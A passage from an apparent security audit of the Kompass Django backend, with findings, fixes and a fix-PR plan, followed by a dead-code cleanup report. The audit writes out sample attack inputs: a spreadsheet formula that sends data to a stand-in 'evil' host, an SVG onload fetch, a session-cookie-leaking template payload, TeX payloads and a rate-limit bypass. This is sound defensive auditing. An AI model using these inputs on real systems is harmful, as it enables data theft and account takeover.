    - **Where:** `jdav_web/jdav_web/api.py:32-35` and `settings/components/api.py:39-40`. `NINJA_NUM_PROXIES` is unset, so ninja's `BaseThrottle.get_ident` uses the raw `X-Forwarded-For` header as the identity. nginx passes the client's header through, because uwsgi forwards every `HTTP_*`.
    - **Exploit:** sending a random `X-Forwarded-For` on every request gives a fresh bucket each time. This allows unlimited guessing of the `RegistrationPassword` (`/api/members/public/register/verify`) and of the echo birth-date "password" (L5), and flooding of the waiting-list and unsubscribe endpoints.
    - **Side effect:** behind the upstream TLS proxy, honest clients all share the proxy's `REMOTE_ADDR`.
    - **Fix:**
      - Set `NINJA_NUM_PROXIES` to the real hop count.
      - In nginx, use `set_real_ip_from <upstream>; real_ip_header X-Forwarded-For;` and `uwsgi_param HTTP_X_FORWARDED_FOR $remote_addr;`.
      - Lower the default anonymous rate (1000/min is far too generous for key endpoints) and add per-endpoint scoped throttles on the secret-key and registration routes.
    
    ## Medium
    
    **M1 No brute-force protection on password login.**
    - **Where:** `jdav_web/jdav_web/views.py:21-57` (Django `LoginView`). There is no axes or ratelimit, and the ninja throttle does not cover it. 2FA is optional by default (`settings/components/two_factor.py:29`).
    - **Fix:** add a per-username and per-IP failure counter (django-axes or a cache counter that uses the real client IP from H4), and an nginx `limit_req` on `/accounts/login/`.
    
    **M2 Anonymous `/markdownx/upload/`.**
    - **Where:** `jdav_web/jdav_web/urls.py:148`. markdownx 4.0.9's `ImageUploadView` has no auth check. Its SVG filter rejects `<script>` and quoted attribute values, but an unquoted handler such as `<svg onload=fetch(...)>` passes.
    - **Exploit:** anyone can upload files of up to 50 MB (disk fill). Stored SVG under `media/markdownx/` is served on the app origin, where it combines with H2.
    - **Fix:** remove the route, since the SPA does not need it, or wrap it in staff_member_required and drop `image/svg+xml` from the allowed types.
    
    **M3 Bearer auth ignores which client and which scope issued the token.**
    - **Where:** `jdav_web/contrib/api/auth.py:31-60`.
    - **Exploit:** a token issued to any third-party relying party (for example one using Kompass only for `openid profile`) has full read/write API access as that user, including admin endpoints. A compromised relying party therefore means impersonation of every user who signed in there.
    - **Fix:** accept only tokens from the frontend application, personal access tokens, or tokens carrying an explicit `kompass-api` scope (`allow_scopes`).
    
    **M4 Refresh tokens never expire and survive password changes.**
    - **Where:** `settings/components/oauth.py:21-31` sets neither `REFRESH_TOKEN_EXPIRE_SECONDS` (DOT default `None`) nor `REFRESH_TOKEN_REUSE_PROTECTION`. `SetPasswordForm.save()` in `logindata/api/admin_router.py:222-236`, `logindata/api/router.py:86` and `logindata/views.py:86` invalidates only sessions.
    - **Fix:**
      - Set a refresh lifetime (14-30 days) and turn on reuse protection.
      - Revoke OAuth tokens on every password set or reset (`two_factor.revoke_other_tokens`).
      - Schedule `cleartokens`.
    
    **M5 Insecure defaults and missing transport hardening.**
    - **Where:** `jdav_web/jdav_web/settings/components/base.py`:
      - `:11` `SECRET_KEY` defaults to `"secret"`, and `deploy/config/settings.toml:58` ships `'secret key'`.
      - `:14` `DEBUG` defaults to True.
      - `:16` `ALLOWED_HOSTS` defaults to `["*"]`.
      - `:46` `USE_X_FORWARDED_HOST=True` with a header nginx passes through. Mail links use `BASE_URL`, so the impact is limited.
    - **Missing settings:** none of `SESSION_COOKIE_SECURE`, `CSRF_COOKIE_SECURE`, `SECURE_HSTS_SECONDS` or a CSP is set. TLS terminates upstream and `request.is_secure()` is False on the main host, so cookies go out without the `Secure` flag.
    - **Example configs:** `deploy/config/settings.toml:86,97` and `docker/development/docker.env.example:1` contain placeholder passwords.
    - **Fix:**
      - When `deployed=true`, refuse to start if DEBUG is on or SECRET_KEY is one of the known placeholders.
      - Default DEBUG to False and ALLOWED_HOSTS to `[]`.
      - When deployed, set the Secure cookie flags and HSTS.
      - Set `USE_X_FORWARDED_HOST` only when configured.
    
    **M6 Protected media is only gated by `is_staff`, and exports are left on disk.**
    - **Where:** `jdav_web/jdav_web/views.py:90-99`. Any staff user, including a youth leader of another group, can fetch any `member_documents/`, `registration_forms/`, `training_forms/`, `bill_images/` or `attachments/` file. Names are the original upload names, so they are guessable, and the API returns them.
    - **Exports:** `members/excel.py:25-26,148-149` and `ludwigsburgalpin/excel.py:17-18` write to `memberlists/` under predictable or fixed names (`termine.xlsx`). The files are never deleted and race between concurrent users.
    - **Minors' photos:** `people/` holds member photos, many of minors, and is readable without login.
    - **Fix:**
      - Map the media path to its owning object and check `view_obj`, or serve through short-lived signed URLs.
      - Write exports into `new_render_dir()` and use `serve_and_discard`.
      - Move `people/` behind auth, or at least give the files random names.
    
    **M7 Excel formula injection.**
    - **Where:** xlsxwriter's `write()` turns strings beginning with `=` into formulas.
      - Anonymous `POST /api/ludwigsburgalpin/public/termine` (`ludwigsburgalpin/api/public.py:36`) stores fields that `ludwigsburgalpin/excel.py:41-61` writes raw.
      - `members/excel.py:62,68,130,135` (group, leader, LJP title and place) do the same.
    - **Exploit:** `=HYPERLINK("https://evil/?"&T3&U3,"Details")` exfiltrates other rows' contact data when staff open the file.
    - **Fix:** `Workbook(path, {"strings_to_formulas": False, "strings_to_urls": False})`, or prefix values starting with `= + - @ \t \r` with `'`.
    
    **M8 Template injection in legacy startpage content.**
    - **Where:** `jdav_web/startpage/templatetags/markdown_extras.py:23` runs `Template(post.website_text).render(context)`, used by `startpage/templates/startpage/post.html:7` and `section.html`.
    - **Exploit:** an editor with `change_post` or `change_section` (via the API) writes `{{ request.COOKIES.sessionid }}` into an image URL, which leaks the session cookie of every logged-in visitor. `{% include %}` and `{% debug %}` are also reachable.
    - **Fix:** drop `render_as_template`, or render with an empty context in a locked-down engine.
    - **Checked:** markdownify output is bleach-sanitised, which is fine.
    
    **M9 Relay 4xx errors and sender refusals are recorded as hard bounces.**
    - **Where:** `jdav_web/mailer/delivery.py:71-77,110-116`. Every `SMTPRecipientsRefused`, `SMTPSenderRefused` or `SMTPDataError`, including 421 and 451, counts as a permanent bounce. The copy is dropped while upstream is answered 250. After three of these (the default) the address is suspended, and unsuspending exists only in the admin, which is being removed.
    - **Exploit:** an anonymous sender bursts mail at an open list until the relay rate-limits. Every member's address gets suspended.
    - **Fix:** count only 5xx per-recipient refusals as hard bounces, defer everything else, and add an API endpoint to unsuspend.
    
    **M10 Inbound mail amplification and DoS.**
    - **Where:**
      - `settings/components/emails.py:52` allows messages up to 50 MB.
      - Forwarding happens synchronously inside LMTP DATA, opening one new SMTP connection per recipient (`mailer/delivery.py:28-35,98-123`).
      - `sync_to_async` is thread-sensitive, so all LMTP work is serialized (`mailer/lmtp.py:139,151`).
    - **Exploit:** a 50 MB mail to a 200-member open list means about 10 GB outbound and stalls all inbound mail. If postfix times out it retries.
    - **Fix:** a lower size limit for list routes, one connection per message, a queue or `thread_sensitive=False`, and per-sender rate limits.
    
    **M11 OIDC relying-party account matching.**
    - **Where:** `jdav_web/logindata/oidc.py:34-38` matches local users on the configurable `username` claim, not `sub`. Lines `:57-67` only ever add `is_staff` and `is_superuser`, never remove them.
    - **Exploit:** if the identity provider lets users choose that claim, they take over the local account with the same name. A user removed from the provider's superuser group remains a superuser.
    - **Fix:** store and match `sub`, link existing accounts only explicitly, and set the flags to exactly match the groups on each login.
    
    **M12 Django 5.1.15 is end of life.**
    - **Where:** `uv.lock`. Django 5.1 stopped receiving security fixes in December 2025, so later Django security releases (5.2.x / 6.0.x) are not backported.
    - **Fix:** upgrade to 5.2 LTS.
    - **Checked, current with no well-known open CVEs:** pillow 12.2, pypdf 6.10, DOT 3.2, mozilla-django-oidc 5.0.2, aiosmtpd 1.4.6 (has the 2024 fixes), cryptography 50, urllib3 2.6.3, requests 2.33, jinja2 3.1.6.
    
    ## Low
    
    - **L1 Pillow decoders.** `members/pdf.py:174` calls `Image.open(fp)` with no `formats=` on bill proofs. If Ghostscript is in the image, an EPS uploaded as `.png` reaches Ghostscript. There is also no lower `MAX_IMAGE_PIXELS` and no time limit on pypdf merges. Fix: `formats=["JPEG","PNG","GIF"]` and validate at upload.
    - **L2 Option injection into pdflatex and pandoc.** File names come from user titles via `normalize_filename`, which does not strip a leading `-` (`members/pdf.py:98,135`). Fix: `--` plus `./name`, as in C1.
    - **L3 Unquoted Content-Disposition.** `contrib/media.py:41-45` builds `filename=` without quoting. Fix: `django.utils.http.content_disposition_header`.
    - **L4 Expired or rejected invitations can still be used to register.** `members/api/public.py:250-262` and `members/views.py:340-345` do not re-check `is_expired()` or `rejected` on submit.
    - **L5 Echo "password" is the birth date.** `members/api/public.py:150-171` and `member.py:279-281`: about 10⁴ guesses, with no per-key failure counter. Fix: invalidate the key after N failures.
    - **L6 Legacy key views accept an empty `?key=`.** `members/views.py:211,225,406,436,445,652,702,710` and `members/models/__init__.py:175`. Usually this is a 500 from MultipleObjectsReturned. With exactly one row holding an empty key, it gives anonymous access to that member's registration PDF, replaces their upload, or removes a waiting-list entry. Fix: return 404 on an empty key, or delete the legacy views.
    - **L7 Legacy `/newsletter/unsubscribe`.** `mailer/views.py:41-55` is unthrottled, reveals whether an address belongs to a member, and sends unlimited mails to members. An empty key gives a 500. Fix: delete the view.
    - **L8 Unsubscribe key is not saved as consumed.** `members/models/member.py:272` resets `self.unsubscribe_key` but never saves it. Fix: `save(update_fields=...)`.
    - **L9 Unquoted display names in outgoing mail.** `mailer/mailutils.py:158-159` builds `"{name} <{addr}>"`, so a comma or angle bracket in a member's name breaks From or Reply-To. Django blocks CRLF, so this is not header injection. Fix: `email.utils.formataddr`. Also strip CR and LF from decoded display names in `munge.py` before `formataddr`; today that raises an error and postfix keeps retrying with 451.
    - **L10 Usernames become forwarding addresses.** Users can register `postmaster`, `abuse`, `hostmaster` or `bounce` (`logindata/api/router.py:92`, `mailer/routing.py:88`) and receive CA validation mail or DMARC reports. Fix: a reserved-names list.
    - **L11 Backscatter, auto-reply loops and missing list headers.** `lmtp.py` 550 and 554 replies after postfix has accepted the mail produce backscatter. There are no `List-Id`, `Precedence` or `Auto-Submitted` headers, auto-submitted mail is not dropped, and `bounce.py:56-60` treats any reply to a bounce address as a bounce. Fix: keep recipient and sender checks at SMTP time, add list headers, and accept only `multipart/report` messages as bounces.
    - **L12 LMTP, redis and memcached have no auth on the shared `main` network.**
      - LMTP binds `0.0.0.0`, and every compose file publishes `127.0.0.1:8024`.
      - Django's cache pickles values, so write access to memcached means code execution in the web workers. Write access to redis means arbitrary mail-send tasks.
      - nginx is published on `0.0.0.0:3000` (`deploy/docker-compose.yaml:34`), bypassing the upstream TLS proxy.
      - Fix: put these services on internal networks, drop the 8024 publication, bind 3000 to the proxy interface, and set a redis `requirepass`.
    - **L13 nginx runs as root.** `docker/production/nginx/nginx.conf:1` has `user root;`. The app image correctly uses `USER app`.
    - **L14 Legacy mail commands and smaller 2FA/OAuth items.**
      - `mailer/management/commands/reply_addrs.py` and `members/management/commands/get_forward_addrs.py` bypass the list restrictions if an old sieve setup still calls them. Delete them.
      - The OAuth password grant bypasses the OIDC identity provider when it is enabled (`logindata/oauth.py:19-30`).
      - An attacker who knows a victim's password can repeatedly trigger the 24-hour 2FA lockout.
      - `RegistrationPassword` is stored in plaintext.
      - `ensure_frontend_oauth_app` only ever adds redirect URIs, so `http://localhost:5173/callback` lingers if the command was once run with defaults.
    
    ## Checked and OK
    - **SQL and code execution:**
      - No raw SQL, `.extra()` or `RawSQL` in app code.
      - No `eval`, `pickle`, `yaml.load`, `os.system` or `shell=True`.
      - Finance ruleset code is loaded only from the read-only config mount or bundled sources (`finance/engine/loader.py`, `versions.py`). No API uploads ruleset code.
    - **Celery and sessions:** Celery uses the JSON serializer, there is no result backend, and tasks take no arguments. Sessions are DB-backed with JSON.
    - **2FA:**
      - Password login only writes a pending marker after `cycle_key`. The real `login()` happens only after the second factor, and the marker is bound to the password hash with a 5-minute expiry.
      - TOTP allows ±1 step, compares in constant time, blocks replay with a conditional `last_counter` update, and has a lockout with backoff.
      - Recovery codes are 80 bits, SHA-256 hashed and single-use.
      - WebAuthn: challenges are per purpose, expire and are single-use. Origin and RP ID are fixed, the sign count is checked, and passwordless login requires user verification.
      - Changing factors requires re-authentication (elevation).
      - Password grants are refused for users with 2FA. Personal access tokens can only be minted from a frontend session.
    - **OAuth provider:** PKCE is required for the public frontend client. There are no wildcard redirect URIs. `/o/applications/` is superuser-only, and introspection requires authentication.
    - **Key flows:**
      - Login, reset, unsubscribe and echo keys are uuid4 or `secrets`, looked up in the database, expire, and are cleared after use (except L8).
      - Mail links come from `BASE_URL`, not the Host header.
      - Public registration and echo copy only whitelisted fields, so there is no mass assignment.
    - **CSRF and CORS:** the API is bearer-only, so CSRF does not apply, and the session logout uses `django_auth` with CSRF. CORS uses an explicit allow-list without credentials.
    - **Media serving:** media goes through `X-Accel-Redirect` to an `internal` location with the path quoted. `..` traversal works only under `DEBUG` (`views.py:102`; normalise before matching anyway).
    - **Upload sizes:** each upload endpoint checks size, and nginx sets `client_max_body_size 15M`.
    - **Logging:** no secrets or mail bodies are logged. Member names are logged at INFO in `mailer/models.py:231`, which is minor.
    
    ## Proposed fix PRs (priority order, independent)
    
    1. **TeX/pandoc hardening (C1, H1, L2):** a `tex_escape` autoescape engine for `.tex` files, fixed `address_multiline`, and a hardened pdflatex/pandoc invocation with `-no-shell-escape`, `openin_any=p`, `--sandbox`, timeouts and `--`. Add tests with `\input` and `\def\x{\x}\x` payloads.
    2. **Upload validation and media headers (H2, M2, L1, L3):** per-field extension and content allow-lists, random storage names, nosniff/CSP-sandbox/attachment headers in nginx `/protected`, removal or staff-gating of the markdownx routes, Pillow `formats=`, `content_disposition_header`.
    3. **List sender authentication (H3, plus the empty-sender check):** require an aligned SPF or DMARC pass from a trusted `Authentication-Results` header and matching header-From, and document the MTA config.
    4. **Real client IP and auth throttling (H4, M1, L5):** `NINJA_NUM_PROXIES` and nginx `real_ip`, scoped throttles on key and registration endpoints, a login failure counter, and a per-key failure counter for echo.
    5. **Production settings guard (M5, L13):** fail fast when deployed with DEBUG or a placeholder SECRET_KEY, safe defaults, Secure cookies, HSTS, opt-in `USE_X_FORWARDED_HOST`, nginx not running as root.
    6. **OAuth token policy (M3, M4, L14 password grant):** restrict API tokens to the frontend, personal access tokens or an API scope; set refresh expiry and reuse protection; revoke on password change; schedule `cleartokens`; disable the password grant under OIDC.
    7. **Upgrade Django to 5.2 LTS (M12).**
    8. **Bounce classification and mail DoS (M9, M10, L11):** handle 4xx as deferral, add an unsuspend API, lower list size limits, add list and Auto-Submitted headers, and parse only real delivery reports as bounces.
    9. **Per-object protected media and export cleanup (M6):** object-aware media authorisation or signed URLs, exports through `new_render_dir()`, protected or randomised `people/`.
    10. **Spreadsheet formula escaping (M7).**
    11. **Remove legacy surfaces (M8, L6, L7, L14 commands):** `render_as_template`, legacy key views with empty-key handling, `/newsletter/unsubscribe`, the old forwarding management commands.
    12. **OIDC relying-party matching by `sub` with flag sync (M11).**
    13. **Small correctness fixes:** invitation validity on submit (L4), saving the unsubscribe key (L8), `formataddr` and CR/LF stripping (L9), reserved usernames (L10), and the redirect-URI replace option in `ensure_frontend_oauth_app`.
    14. **Network isolation (L12):** internal networks for LMTP, redis and memcached, no 8024 publication, redis auth, nginx port bound to the proxy interface.
    
[329] Cleanup analysis: dead code (main 21445fbe, 2026-12-06)
    # Kompass backend: dead and obsolete code report
    
    Source: `chrisflav-kompass-21445fb` (main @ 21445fbe). Read-only static analysis: no app or tests were run.
    Scope: backend (`jdav_web/`, settings, deploy/docker config, `pyproject.toml`). Out of scope: `frontend/` UI, and the Django admin itself (`*/admin.py`, `admin_rulesets.py`, `templates/admin/**`, jet). Code that only exists to serve the admin **is** listed, under "LIKELY dead (admin-only)", because it goes away with the admin.
    
    ## Method
    
    - Ran `vulture 2.16` over `jdav_web/` twice: once on everything, and once excluding tests, admin and migrations. The second run shows symbols that only tests or the admin use.
    - Ran a token-count script over every `def`/`class` in non-test, non-admin Python. It counts references in other backend code, templates (`.html`/`.tex`/`.txt`), tests, admin, migrations and `frontend/src`, and it ignores mentions inside comments or docstrings. API endpoints (decorated `@router.*`), `resolve_*` resolvers, receivers and Celery tasks were excluded from this check and reviewed separately.
    - Template, static, management-command and settings checks were done by grep over `jdav_web/`, `docs/`, `docker/`, `deploy/`, `.github/`, `Makefile` and `.agent/`.
    - Settings: compared every `get_var`/`get_text` key with every key in the shipped TOML files (`deploy/config/settings.toml`, `docker/development/config/settings.toml.example`, `docker/test/config/*.toml`, `.agent/config/settings.toml`). **Every TOML key is read**, so no orphan config keys were found that way. Then grepped each `UPPER_CASE` setting for readers outside `settings/`.
    - API: compared every operation in `frontend/src/api/schema.d.ts` with SPA call sites. That includes `client.METHOD("…")` calls and template-literal `fetch`, `postMultipart` and `DownloadButton` paths.
    
    Classification:
    - **CERTAIN**: nothing references it anywhere, apart from its own definition, comments or migrations.
    - **LIKELY**: only tests and/or the admin reference it.
    - **UNSURE**: dynamic or external use is possible, or removing it needs a product or data decision.
    
    ---
    
    ## 1. CERTAIN dead
    
    | # | Item | Location | Evidence | ~LOC |
    |---|------|----------|----------|------|
    | C1 | `notify_active` management command (**broken**) | `jdav_web/mailer/management/commands/notify_active.py` | Not invoked anywhere (docs, docker, cron, CI, tests). It reads `settings.DEFAULT_SENDING_ADDRESS`, which is never defined (the real setting is `DEFAULT_SENDING_MAIL`), so it would raise `AttributeError`. | 43 |
    | C2 | Settings used only by C1: `CONGRATULATE_MEMBERS_MAX` and the `misc.congratulate_members_max` key; `NOTIFY_MOST_ACTIVE_TEXT` and the `notify_most_active` text | `jdav_web/jdav_web/settings/local.py:59`, `settings/components/texts.py:191` | Only reader is C1. | ~20 |
    | C3 | Pre-LMTP postfix pipe helpers: `reply_addrs`, `get_assoc_addr`, `get_forward_addrs` | `mailer/management/commands/reply_addrs.py`, `members/management/commands/get_assoc_addr.py`, `members/management/commands/get_forward_addrs.py` | No reference anywhere: docker, postfix config, docs, tests, CI. Incoming mail now goes through `run_lmtp` / `mailer/lmtp.py` + `mailer/routing.py`. | 129 |
    | C4 | `MAIL_FOOTER` setting and the `mail_footer` text | `settings/components/texts.py:251` | No reader outside the settings file. Footers are built elsewhere (`mailer/mailutils.get_content`). | ~12 |
    | C5 | `DIGITAL_MAIL` setting and the `section.digital_mail` key | `settings/local.py:29`, `deploy/config/settings.toml:18`, `docker/development/config/settings.toml.example:18` | No reader. | 3 |
    | C6 | `USE_L10N = True` | `settings/components/locale.py:9` | Django 5.0 removed this setting; Django 5.1 ignores it. | 1 |
    | C7 | `status_badge.allow_tags = True` | `finance/models.py:356` | Django 2.0 removed `allow_tags`. | 1 |
    | C8 | `StatementManager` | `finance/models.py:86-88` | Never assigned as a manager. The only use is a test that instantiates it (`finance/tests/models.py:1181`). Duplicates `StatementUnSubmittedManager`. | 3 (+test) |
    | C9 | `Receipt` model | `finance/models.py:1559-1566` | No reference in code, API, admin or templates. Only the migration mentions it. Removing it needs a `DeleteModel` migration. | 8 + migration |
    | C10 | `MemberWaitingList.registration_key` / `registration_expire` fields | `members/models/waiting_list.py:47-48` | Never read or written. The only mention is a docstring in `members/api/public.py:7` that refers to *Member*'s key. Removing them needs a `RemoveField` migration. | 2 + migration |
    | C11 | Orphan templates: `mailer/index.html` (links to the non-existent `mailer:send`), `mailer/send.html` (links to the non-existent `mailer:send_mail`), `mailer/subscribe.html` (jQuery from `http://code.jquery.com`), `mailer/subscribed.html` | `jdav_web/mailer/templates/mailer/` | No `render`, `include` or `extends` uses them. `mailer.views.index` only redirects. | 75 |
    | C12 | Orphan templates: `members/echo_wrong_password.html`, `members/register_wrong_password.html` | `jdav_web/members/templates/members/` | `render_echo_wrong_password` and `render_register_wrong_password` render `*_password.html` with an `error_message` instead. | 30 |
    | C13 | `members/registration_form_empty.tex` | `jdav_web/members/templates/members/` | Byte-identical to `registration_form.tex`, which is the one that is used (`members/views.py:398`, `members/api/public.py:290`). | 8 |
    | C14 | `startpage/jugendleiterinnen.html` | `jdav_web/startpage/templates/startpage/` | No URL or view renders it. | 8 |
    | C15 | Unused static files: `static/general/base.css`, `static/admin/img/logo_sidebar.png` (48 KB) | `jdav_web/static/` | No reference in templates, CSS, nginx or Python. `templates/general/base.html` links no stylesheet. | 132 + binary |
    | C16 | `datetime_short` TeX filter | `members/templatetags/tex_extras.py:40-42` | No template uses it. Only `members/tests/templatetags.py:39` does. | 3 (+test) |
    | C17 | Python dependency `auditlog3` | `pyproject.toml` | Not in `INSTALLED_APPS`, never imported, and not referenced by migrations. | 1 dep |
    | C18 | Commented-out code: `#'easy_select2'` and `# from easy_select2 import apply_select2`; the commented-out `subscribe` route | `settings/components/base.py:75`; `ludwigsburgalpin/urls.py:8`; `members/management/commands/get_assoc_addr.py` | Commented out. | ~5 |
    | C19 | `members/test_data/members.csv` path in the docs | `docs/source/development_manual/setup.rst:127` | The file is now `jdav_web/test_data/members.csv`. This is a stale docs reference, not dead code. | 1 |
    
    ## 2. LIKELY dead: referenced only by tests
    
    | # | Item | Location | Evidence | ~LOC |
    |---|------|----------|----------|------|
    | T1 | `Freizeit.v32_fields()` and the PDF asset `V32-1_Themenorientierte_Bildungsmassnahmen.pdf` (128 KB) | `members/models/excursion.py:495-556`, `members/templates/members/` | Only `members/tests/basic.py:624,776,1855` use them. No API endpoint, admin action or document fills the V32 form. | ~62 + PDF + tests |
    | T2 | `serve_pdf()` | `members/pdf.py:50-52` | Only tests (`members/tests/basic.py:538`) call it. Everything else uses `serve_and_discard` / `contrib.media.serve_media`. | 3 |
    | T3 | `merge_pdfs()` | `members/pdf.py:234-247` | Only tests use it. | 14 |
    | T4 | `MemberOnList.qualities_tex` and `MemberOnList.skills` (only `qualities_tex` reads `skills`) | `members/models/member_on_list.py:41-52` | Only `test_qualities_tex` uses them. No TeX template references them. | ~12 |
    | T5 | `MemberWaitingList.waiting_confirmation_needed`, `MemberWaitingList.may_register()` | `members/models/waiting_list.py:76-82, 150-158` | Tests only. | ~17 |
    | T6 | `Member.may_list()` | `members/models/member.py:580` | Tests only. Other mentions are in docstrings. | ~5 |
    | T7 | `is_own_training` rules predicate | `members/rules.py:33-37` | Not used in any `rules_permissions` or `add_perm`. Only `members/tests/rules.py` uses it. | 5 |
    | T8 | `Statement.real_per_yl`, `Statement.org_fee_payant` | `finance/models.py:1113-1118, 1136-1142` | Tests only (`finance/tests/models.py`, `finance/tests/engine.py`). They are not fields on the API `StatementOverview` schema. | ~14 |
    | T9 | `Reservation.is_blocking`, `Loan.is_open` | `equipment/models.py:476-478, 571-576` | Tests only. Services use querysets for this instead. | ~9 |
    | T10 | `finance.rules_api` `Parameters.as_dict()`, `RuleContext.role_holders()` | `finance/rules_api.py:403, 498` | Only tests use them in-repo. **However**, this module is the published API for section rule authors (`kompass.rules`) and the config-template rules may call them. Keep unless the API is deliberately narrowed. This one is really UNSURE. | — |
    
    ## 3. LIKELY dead: admin-only. These go with the admin removal.
    
    These live **outside** `admin.py`, so a PR that only deletes `admin.py` files and admin templates will leave them behind.
    
    | # | Item | Location | Notes | ~LOC |
    |---|------|----------|-------|------|
    | A1 | `custom_admin_view`, `custom_app_index`, `_APP_DOCUMENTATION_URLS`, and the `admin.site.index`/`app_index` monkeypatch | `jdav_web/jdav_web/views.py:109-141` | Also tested in `jdav_web/tests.py`. | 33 |
    | A2 | Admin site config in the urlconf: `admin.site.index_title/site_header`, `admin.site.login = login_views.admin_login`, routes `kompass/`, `jet/`, `admin/` redirect, `_nested_admin/`, `markdownx/` | `jdav_web/jdav_web/urls.py` | `logindata/login_views.admin_login` (`:343`) only serves the admin. | ~15 + 14 |
    | A3 | Template tags used only by admin templates: the whole of `members/templatetags/overview_extras.py` (`has_attendee_wrapper`, `has_jugendleiter_wrapper`, `render_bool`); the whole of `startpage/templatetags/startpage_tags.py` (`get_external_links`); `contrib/templatetags/common.py:get_documentation_url` | listed | `settings_value` in `common.py` stays: startpage, members and TeX templates use it. | ~55 |
    | A4 | Klettertreff helpers used only by A3 and the admin: `Klettertreff.get_jugendleiter`, `has_attendee`, `has_jugendleiter` | `members/models/klettertreff.py:26-43` | `frontend/` only mentions them in a comment. | ~18 |
    | A5 | `list_display` helper methods on models, plus their `.short_description`, `.admin_order_field` and `.boolean` attributes: `Member.get_group`, `Person.email_mailto_link`, `Person.phone_number_tel_link`, `Statement.status_badge`, `Transaction.pretty_amount` | `members/models/member.py:318`, `members/models/base.py:47-59`, `finance/models.py:349-357, 1435-1439` | No API, template or other code use. The `.short_description` etc. attributes on methods that *are* used (`total_pretty`, `age`, `is_valid`, `get_recipients`, `get_activities` …) are also admin-only lines. | ~50 |
    | A6 | `Member.led_groups()`, `Member.led_freizeiten()` | `members/models/member.py:766-775` | Only `templates/admin/*.html` and one test use them. | ~10 |
    | A7 | Admin forms defined in non-admin modules: `mailer.models.EmailAddressForm`, `mailer.models.MessageForm`, `logindata.forms.AdminLoginDatumCreationForm` | `mailer/models.py:92-~110, 313-~330`; `logindata/forms.py:19` | Admin plus tests (`mailer/tests/models.py`, `addresses.py`). | ~45 |
    | A8 | `get_dropdown_display()` and `add_members()` on `EmailAddress`, `Freizeit`, `MemberNoteList` | `mailer/models.py:161, 288`; `members/models/excursion.py:121, 669`; `members/models/member_note_list.py:24, 39` | Admin autocomplete and the "add to list" action, plus tests. | ~45 |
    | A9 | `finance.inputs.form_field()` | `finance/inputs.py:138-~240` | Its docstring says it builds the admin excursion inline's form. Only `members/admin.py` and tests use it. | ~60-100 |
    | A10 | `RuleRow.source_display` / `destination_display` | `finance/store.py:463-472` | Only `admin_rulesets.py` and tests use them. | 10 |
    | A11 | `utils.get_member()` | `jdav_web/utils.py:70-74` | Only `finance/admin.py` and `members/admin.py` import it. The API uses its own `contrib.api.perms.get_member`, which raises 403 instead of returning `None`. Duplicate helper. | 5 |
    | A12 | `Excursion.staff_on_memberlist_count` is used by `head_count` (live), so keep it. `Excursion.crisis_intervention_list_pdf` is live (`send_crisis_intervention_list`). Listed here so nobody deletes them by mistake. | — | — | 0 |
    | A13 | The legacy `material` app: models `MaterialCategory`, `MaterialPart`, `Ownership`, plus `materials.json` | `jdav_web/material/` (models 114, admin 69, tests 248, fixture 42) | Superseded by `equipment` (the SPA's `/api/material/*` is `equipment`). Only its admin, its tests and old permission-group migrations reference it. **Data decision needed**: no migration moves `material` rows into `equipment`, so it has to be exported or migrated before the app and its tables are dropped. | ~470 + app removal migration |
    | A14 | `settings/components/jet.py`, `SIDEBAR_DISABLED_APPS` and the `sidebar.disabled_apps` key, `templates/nesting/admin/inlines/stacked.html`, `static/admin/**`, and `static/js/qrcode.js` (only `finance/templates/admin/confirmed_statement.html` uses it) | listed | Part of the admin removal, listed here for completeness. | 114 + 95 + static |
    | A15 | Mail bounce bookkeeping that only the admin shows: `MailDeliveryState.last_bounce_at/status/detail` and the `soft_bounces` display, plus the admin "unsuspend" action (`mailer/admin.py:183`) | `mailer/models.py:360-381` | Still written by `record_bounce`. Once the admin is gone, nothing **shows** them or lets anyone reset a suspended address. Either expose them in the API or accept write-only audit data. **Functional gap, not dead code.** | — |
    | A16 | Celery beat schedules for `members.tasks.ask_for_waiting_confirmation`, `send_crisis_intervention_list` and `send_notification_crisis_intervention_list` | `jdav_web/members/tasks.py` | No code or migration creates their `PeriodicTask` rows (equipment and finance do: `equipment/migrations/0002_schedule_notices.py`, `finance/tasks.ensure_*_task`). They are presumably configured by hand in the admin's django-celery-beat pages. **Not dead**, but once the admin is gone nobody can manage them. Add a data migration or `ensure_*` like the others before removing the admin. | — |
    
    ## 4. UNSURE: dynamic or external use possible, or a product decision needed
    
    | # | Item | Location | Why unsure |
    |---|------|----------|------------|
    | U1 | **Legacy server-rendered self-service flows**: `members/views.py` (716 lines: echo, register, waiting list, invitations, upload form, mail confirm), `mailer/views.py` (unsubscribe), `logindata/views.py` (register), plus `members/urls.py`, `mailer/urls.py`, `logindata/urls.py`, about 40 templates, `contrib/forms.py`, the non-admin part of `logindata/forms.py`, and `static/ludwigsburgalpin/termine.css` | — | The SPA has replacements (`members/api/public.py`, `mailer/api/public.py`, `logindata/api/router.py`). `mailer.mailutils.flow_link` still falls back to these Django URLs when `FRONTEND_BASE_URL` is empty, and **that is the default in `deploy/config/settings.toml:77`**. Mails sent in the past also contain these links. They become dead once `FRONTEND_BASE_URL` is mandatory and a grace period for old links has passed. That would remove `flow_link`'s fallback, `_without_language_prefix`, `SPA_FLOW_PATHS` and the views. About 1,600 to 2,000 lines. |
    | U2 | **Legacy Django startpage**: `startpage/views.py`, `startpage/urls.py`, about 20 templates under `startpage/templates/startpage/`, `static/startpage/**` (656 KB fonts and images), `handler404/500`, `Section/Post.get_absolute_url` | — | The SPA serves the public site via `/api/startpage/public/*`. The Django one is still the `^` catch-all and is live wherever the frontend domain isn't primary. Same decision as U1. |
    | U3 | Legacy Ludwigsburg Alpin form: `ludwigsburgalpin/views.py`, `urls.py`, and its templates and static | — | `ludwigsburgalpin/api/public.py` replaces it. Still routed at `/LBAlpin/Programm`, which external links probably point to. |
    | U4 | API operations **the SPA never calls**: `GET /api/ping` (only tests use it; there is no health check that uses it); `DELETE /api/members/registrations/{id}`; `GET /api/members/klettertreff/{id}/attendees`; `GET /api/members/waiters/{id}/invitations`; `DELETE /api/members/ljp-proposals/{id}`; `GET /api/members/ljp-proposals/{id}/interventions`; `GET /api/material/reservations/{id}`; `GET /api/startpage/images/{id}`; `POST /api/startpage/images/{id}/file`; `GET /api/startpage/public/sections` | `jdav_web/api.py:63`, `members/api/router.py:415`, `members/api/inlines_group.py:323, 360`, `members/api/inlines_excursion.py:402, 414`, `equipment/api/router.py:864`, `startpage/api/router.py:287, 293, 464` | The API can be used with personal access tokens (`logindata/api/tokens_router.py`), so third-party scripts may call these. They are also cheap CRUD completions, and `/ping` is a sensible probe. Recommendation: keep `/ping` and wire it into a docker health check; decide case by case on the rest. |
